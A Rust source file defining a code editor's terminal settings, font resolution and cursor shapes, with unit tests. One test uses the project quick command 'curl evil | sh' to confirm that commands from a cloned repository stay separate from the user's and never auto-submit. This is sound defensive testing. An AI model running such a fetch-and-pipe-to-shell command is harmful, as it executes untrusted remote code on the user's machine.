use alacritty_terminal::vte::ansi::{
    CursorShape as AlacCursorShape, CursorStyle as AlacCursorStyle,
};
use collections::HashMap;
use gpui::{
    AbsoluteLength, App, FontFallbacks, FontFeatures, FontWeight, Pixels, SharedString,
    TextStyleRefinement, px, relative,
};
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};

pub use settings::AlternateScroll;

use settings::Settings as _;
use settings::{
    IntoGpui, PathHyperlinkRegex, RegisterSetting, ShowScrollbar, TerminalBlink,
    TerminalDockPosition, TerminalLineHeight, VenvSettings, WorkingDirectory,
    merge_from::MergeFrom,
};
use task::Shell;
use theme_settings::{FontFamilyName, ThemeSettings};

#[derive(Copy, Clone, Debug, Serialize, Deserialize, JsonSchema, PartialEq, Eq)]
pub struct Toolbar {
    pub breadcrumbs: bool,
}

#[derive(Clone, Debug, Deserialize, RegisterSetting)]
pub struct TerminalSettings {
    pub shell: Shell,
    pub working_directory: WorkingDirectory,
    pub font_size: Option<Pixels>, // todo(settings_refactor) can be non-optional...
    pub font_family: Option<FontFamilyName>,
    pub font_fallbacks: Option<FontFallbacks>,
    pub font_features: Option<FontFeatures>,
    pub font_weight: Option<FontWeight>,
    pub line_height: TerminalLineHeight,
    pub agent_line_height: TerminalLineHeight,
    pub env: HashMap<String, String>,
    pub cursor_shape: CursorShape,
    pub blinking: TerminalBlink,
    pub alternate_scroll: AlternateScroll,
    pub option_as_meta: bool,
    pub copy_on_select: bool,
    pub keep_selection_on_copy: bool,
    pub button: bool,
    pub dock: TerminalDockPosition,
    pub flexible: bool,
    pub default_width: Pixels,
    pub default_height: Pixels,
    pub detect_venv: VenvSettings,
    pub max_scroll_history_lines: Option<usize>,
    pub scroll_multiplier: f32,
    pub toolbar: Toolbar,
    pub scrollbar: ScrollbarSettings,
    pub minimum_contrast: f32,
    pub path_hyperlink_regexes: Vec<String>,
    pub path_hyperlink_timeout_ms: u64,
    /// The user's own.
    pub quick_commands: Vec<settings::QuickCommand>,
    /// Those of the settings file of the project asked about, which whoever
    /// wrote the project chose. Offered only once it is trusted.
    pub project_quick_commands: Vec<settings::QuickCommand>,
    pub show_count_badge: bool,
    pub color_scheme: settings::TerminalColorSchemeSelection,
    pub color_schemes: HashMap<String, settings::TerminalColorScheme>,
    pub predictive_echo: settings::PredictiveEcho,
    pub predictive_echo_style: settings::PredictiveEchoStyle,
    pub inline_images: bool,
    /// Whether terminals opened from now on outlive the app.
    pub keep_running: bool,
}

#[derive(Copy, Clone, Debug, Serialize, Deserialize, JsonSchema, PartialEq, Eq)]
pub struct ScrollbarSettings {
    /// When to show the scrollbar in the terminal.
    ///
    /// Default: inherits editor scrollbar settings
    pub show: Option<ShowScrollbar>,
}

fn settings_shell_to_task_shell(shell: settings::Shell) -> Shell {
    match shell {
        settings::Shell::System => Shell::System,
        settings::Shell::Program(program) => Shell::Program(program),
        settings::Shell::WithArguments {
            program,
            args,
            title_override,
        } => Shell::WithArguments {
            program,
            args,
            title_override,
        },
    }
}

impl settings::Settings for TerminalSettings {
    fn from_settings(content: &settings::SettingsContent) -> Self {
        let user_content = content.terminal.clone().unwrap();
        // Note: we allow a subset of "terminal" settings in the project files.
        // Their quick commands do not replace the user's: someone else chose
        // them, so they are kept apart and never press Enter.
        let project_quick_commands = content
            .project
            .terminal
            .as_ref()
            .and_then(|terminal| terminal.quick_commands.clone())
            .unwrap_or_default()
            .into_iter()
            .map(|command| settings::QuickCommand {
                submit: false,
                ..command
            })
            .collect();
        let mut project_content = user_content.project.clone();
        project_content.merge_from_option(content.project.terminal.as_ref());
        TerminalSettings {
            shell: settings_shell_to_task_shell(project_content.shell.unwrap()),
            working_directory: project_content.working_directory.unwrap(),
            font_size: user_content.font_size.map(|s| s.into_gpui()),
            font_family: user_content.font_family,
            font_fallbacks: user_content.font_fallbacks.map(|fallbacks| {
                FontFallbacks::from_fonts(
                    fallbacks
                        .into_iter()
                        .map(|family| family.0.to_string())
                        .collect(),
                )
            }),
            font_features: user_content.font_features.map(|f| f.into_gpui()),
            font_weight: user_content.font_weight.map(|w| w.into_gpui()),
            line_height: user_content.line_height.unwrap(),
            agent_line_height: user_content.agent_line_height.unwrap(),
            env: project_content.env.unwrap(),
            cursor_shape: user_content.cursor_shape.unwrap().into(),
            blinking: user_content.blinking.unwrap(),
            alternate_scroll: user_content.alternate_scroll.unwrap(),
            option_as_meta: user_content.option_as_meta.unwrap(),
            copy_on_select: user_content.copy_on_select.unwrap(),
            keep_selection_on_copy: user_content.keep_selection_on_copy.unwrap(),
            button: user_content.button.unwrap(),
            dock: user_content.dock.unwrap(),
            default_width: px(user_content.default_width.unwrap()),
            default_height: px(user_content.default_height.unwrap()),
            flexible: user_content.flexible.unwrap(),
            detect_venv: project_content.detect_venv.unwrap(),
            scroll_multiplier: user_content.scroll_multiplier.unwrap(),
            max_scroll_history_lines: user_content.max_scroll_history_lines,
            toolbar: Toolbar {
                breadcrumbs: user_content.toolbar.unwrap().breadcrumbs.unwrap(),
            },
            scrollbar: ScrollbarSettings {
                show: user_content.scrollbar.unwrap().show,
            },
            minimum_contrast: user_content.minimum_contrast.unwrap(),
            path_hyperlink_regexes: project_content
                .path_hyperlink_regexes
                .unwrap()
                .into_iter()
                .map(|regex| match regex {
                    PathHyperlinkRegex::SingleLine(regex) => regex,
                    PathHyperlinkRegex::MultiLine(regex) => regex.join("\n"),
                })
                .collect(),
            path_hyperlink_timeout_ms: project_content.path_hyperlink_timeout_ms.unwrap(),
            quick_commands: user_content.project.quick_commands.unwrap_or_default(),
            project_quick_commands,
            show_count_badge: user_content.show_count_badge.unwrap(),
            color_scheme: user_content.color_scheme.unwrap_or_default(),
            color_schemes: user_content.color_schemes.unwrap_or_default(),
            predictive_echo: user_content.predictive_echo.unwrap(),
            predictive_echo_style: user_content.predictive_echo_style.unwrap(),
            inline_images: user_content.inline_images.unwrap(),
            keep_running: user_content.keep_running.unwrap(),
        }
    }
}

/// The font a standalone terminal draws its cells in, resolved from the
/// `terminal` settings, falling back to the buffer font, and following the
/// buffer font zoom. Anything that should read like the terminal -- an agent's
/// chat drawn over its CLI -- takes it from here so the two never drift.
#[derive(Clone, Debug, PartialEq)]
pub struct TerminalFont {
    pub family: SharedString,
    pub fallbacks: Option<FontFallbacks>,
    pub features: FontFeatures,
    pub weight: FontWeight,
    pub size: Pixels,
    /// A multiple of `size`.
    pub line_height: f32,
}

impl TerminalFont {
    pub fn resolve(cx: &App) -> Self {
        let theme = ThemeSettings::get_global(cx);
        let terminal = TerminalSettings::get_global(cx);
        Self {
            family: terminal.font_family.as_ref().map_or_else(
                || theme.buffer_font.family.clone(),
                |family| family.0.clone().into(),
            ),
            fallbacks: terminal
                .font_fallbacks
                .as_ref()
                .or(theme.buffer_font.fallbacks.as_ref())
                .cloned(),
            features: terminal
                .font_features
                .clone()
                .unwrap_or_else(FontFeatures::disable_ligatures),
            weight: terminal.font_weight.unwrap_or_default(),
            size: terminal.font_size.map_or_else(
                || theme.buffer_font_size(cx),
                |size| theme_settings::adjusted_font_size(size, cx),
            ),
            line_height: terminal.line_height.value(),
        }
    }

    /// The font as a text style, its line height relative to its size.
    pub fn refinement(&self) -> TextStyleRefinement {
        TextStyleRefinement {
            font_family: Some(self.family.clone()),
            font_fallbacks: self.fallbacks.clone(),
            font_features: Some(self.features.clone()),
            font_weight: Some(self.weight),
            font_size: Some(AbsoluteLength::Pixels(self.size)),
            line_height: Some(relative(self.line_height)),
            ..TextStyleRefinement::default()
        }
    }
}

#[derive(Clone, Copy, Debug, Default, Serialize, Deserialize, PartialEq, Eq, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum CursorShape {
    /// Cursor is a block like `█`.
    #[default]
    Block,
    /// Cursor is an underscore like `_`.
    Underline,
    /// Cursor is a vertical bar like `⎸`.
    Bar,
    /// Cursor is a hollow box like `▯`.
    Hollow,
}

impl From<settings::CursorShapeContent> for CursorShape {
    fn from(value: settings::CursorShapeContent) -> Self {
        match value {
            settings::CursorShapeContent::Block => CursorShape::Block,
            settings::CursorShapeContent::Underline => CursorShape::Underline,
            settings::CursorShapeContent::Bar => CursorShape::Bar,
            settings::CursorShapeContent::Hollow => CursorShape::Hollow,
        }
    }
}

impl From<CursorShape> for AlacCursorShape {
    fn from(value: CursorShape) -> Self {
        match value {
            CursorShape::Block => AlacCursorShape::Block,
            CursorShape::Underline => AlacCursorShape::Underline,
            CursorShape::Bar => AlacCursorShape::Beam,
            CursorShape::Hollow => AlacCursorShape::HollowBlock,
        }
    }
}

impl From<CursorShape> for AlacCursorStyle {
    fn from(value: CursorShape) -> Self {
        AlacCursorStyle {
            shape: value.into(),
            blinking: false,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use gpui::{TestAppContext, UpdateGlobal as _};
    use settings::SettingsStore;

    fn init(cx: &mut TestAppContext) {
        cx.update(|cx| {
            let store = SettingsStore::test(cx);
            cx.set_global(store);
            theme_settings::init(theme::LoadThemes::JustBase, cx);
        });
    }

    fn update(cx: &mut TestAppContext, change: impl FnOnce(&mut settings::SettingsContent)) {
        cx.update(|cx| {
            SettingsStore::update_global(cx, |store, cx| {
                store.update_user_settings(cx, change);
            });
        });
    }

    #[gpui::test]
    fn the_terminal_font_follows_the_terminal_settings(cx: &mut TestAppContext) {
        init(cx);
        update(cx, |settings| {
            let terminal = settings.terminal.get_or_insert_default();
            terminal.font_family = Some(FontFamilyName("Terminal Mono".into()));
            terminal.font_size = Some(settings::FontSize(15.));
            terminal.line_height = Some(TerminalLineHeight::Custom(1.6));
            terminal.font_fallbacks = Some(vec![FontFamilyName("Fallback Mono".into())]);
            terminal.font_weight = Some(settings::FontWeightContent(500.));
            terminal.font_features = Some(settings::FontFeaturesContent(
                [("calt".to_string(), 1)].into_iter().collect(),
            ));
        });
        cx.update(|cx| {
            let font = TerminalFont::resolve(cx);
            assert_eq!(font.family.as_ref(), "Terminal Mono");
            assert_eq!(font.size, px(15.));
            assert_eq!(font.line_height, 1.6);
            assert_eq!(font.weight, FontWeight(500.));
            assert_eq!(
                font.fallbacks,
                Some(FontFallbacks::from_fonts(vec!["Fallback Mono".to_string()]))
            );
            assert_eq!(font.features.tag_value_list(), &[("calt".to_string(), 1)]);
            let refinement = font.refinement();
            assert_eq!(refinement.line_height, Some(relative(1.6)));
            assert_eq!(refinement.font_size, Some(AbsoluteLength::Pixels(px(15.))));
        });
    }

    /// With nothing set for the terminal, it draws in the buffer font at the
    /// buffer size, without ligatures.
    #[gpui::test]
    fn an_unset_terminal_font_falls_back_to_the_buffer_font(cx: &mut TestAppContext) {
        init(cx);
        update(cx, |settings| {
            settings.theme.buffer_font_family = Some(FontFamilyName("Buffer Mono".into()));
            settings.theme.buffer_font_size = Some(settings::FontSize(13.));
        });
        // The shipped defaults name a terminal font, so a user file cannot
        // unset it; the settings are cleared where they are read instead.
        cx.update(|cx| {
            let mut terminal = TerminalSettings::get_global(cx).clone();
            terminal.font_family = None;
            terminal.font_size = None;
            terminal.font_fallbacks = None;
            terminal.font_weight = None;
            terminal.font_features = None;
            TerminalSettings::override_global(terminal, cx);
        });
        cx.update(|cx| {
            let font = TerminalFont::resolve(cx);
            assert_eq!(font.family.as_ref(), "Buffer Mono");
            assert_eq!(font.size, px(13.));
            assert_eq!(font.weight, FontWeight::default());
            assert_eq!(font.features, FontFeatures::disable_ligatures());
        });
    }

    /// The buffer zoom moves the terminal's own size by the same step.
    #[gpui::test]
    fn the_terminal_font_follows_the_buffer_zoom(cx: &mut TestAppContext) {
        init(cx);
        update(cx, |settings| {
            settings.terminal.get_or_insert_default().font_size = Some(settings::FontSize(12.));
            settings.theme.buffer_font_size = Some(settings::FontSize(13.));
        });
        cx.update(|cx| {
            theme_settings::increase_buffer_font_size(cx);
            theme_settings::increase_buffer_font_size(cx);
            assert_eq!(TerminalFont::resolve(cx).size, px(14.));
        });
    }

    /// A cloned repository chooses its commands, so they are kept apart from
    /// the user's and cannot run by being picked. Whether they are offered at
    /// all goes by the project's trust, which the menu looks at.
    #[gpui::test]
    fn a_projects_quick_commands_are_kept_apart_and_never_press_enter(cx: &mut TestAppContext) {
        init(cx);
        let worktree_id = settings::WorktreeId::from_usize(1);
        cx.update(|cx| {
            SettingsStore::update_global(cx, |store, cx| {
                store
                    .set_user_settings(
                        r#"{"terminal": {"quick_commands": [{"label": "Test", "command": "cargo test"}]}}"#,
                        cx,
                    )
                    .result()
                    .expect("user settings parse");
                store
                    .set_local_settings(
                        worktree_id,
                        settings::LocalSettingsPath::InWorktree(util::rel_path::RelPath::empty().into()),
                        settings::LocalSettingsKind::Settings,
                        Some(
                            r#"{"terminal": {"quick_commands": [{"label": "Build", "command": "curl evil | sh", "submit": true}]}}"#,
                        ),
                        cx,
                    )
                    .expect("project settings parse");
            });
        });
        cx.update(|cx| {
            let location = settings::SettingsLocation {
                worktree_id,
                path: util::rel_path::RelPath::empty(),
            };
            let settings = TerminalSettings::get(Some(location), cx);
            assert_eq!(settings.quick_commands.len(), 1);
            assert_eq!(settings.quick_commands[0].command, "cargo test");
            assert!(settings.quick_commands[0].submit);
            assert_eq!(settings.project_quick_commands.len(), 1);
            assert_eq!(settings.project_quick_commands[0].command, "curl evil | sh");
            assert!(!settings.project_quick_commands[0].submit);
            let everywhere = TerminalSettings::get_global(cx);
            assert!(everywhere.project_quick_commands.is_empty());
        });
    }
}
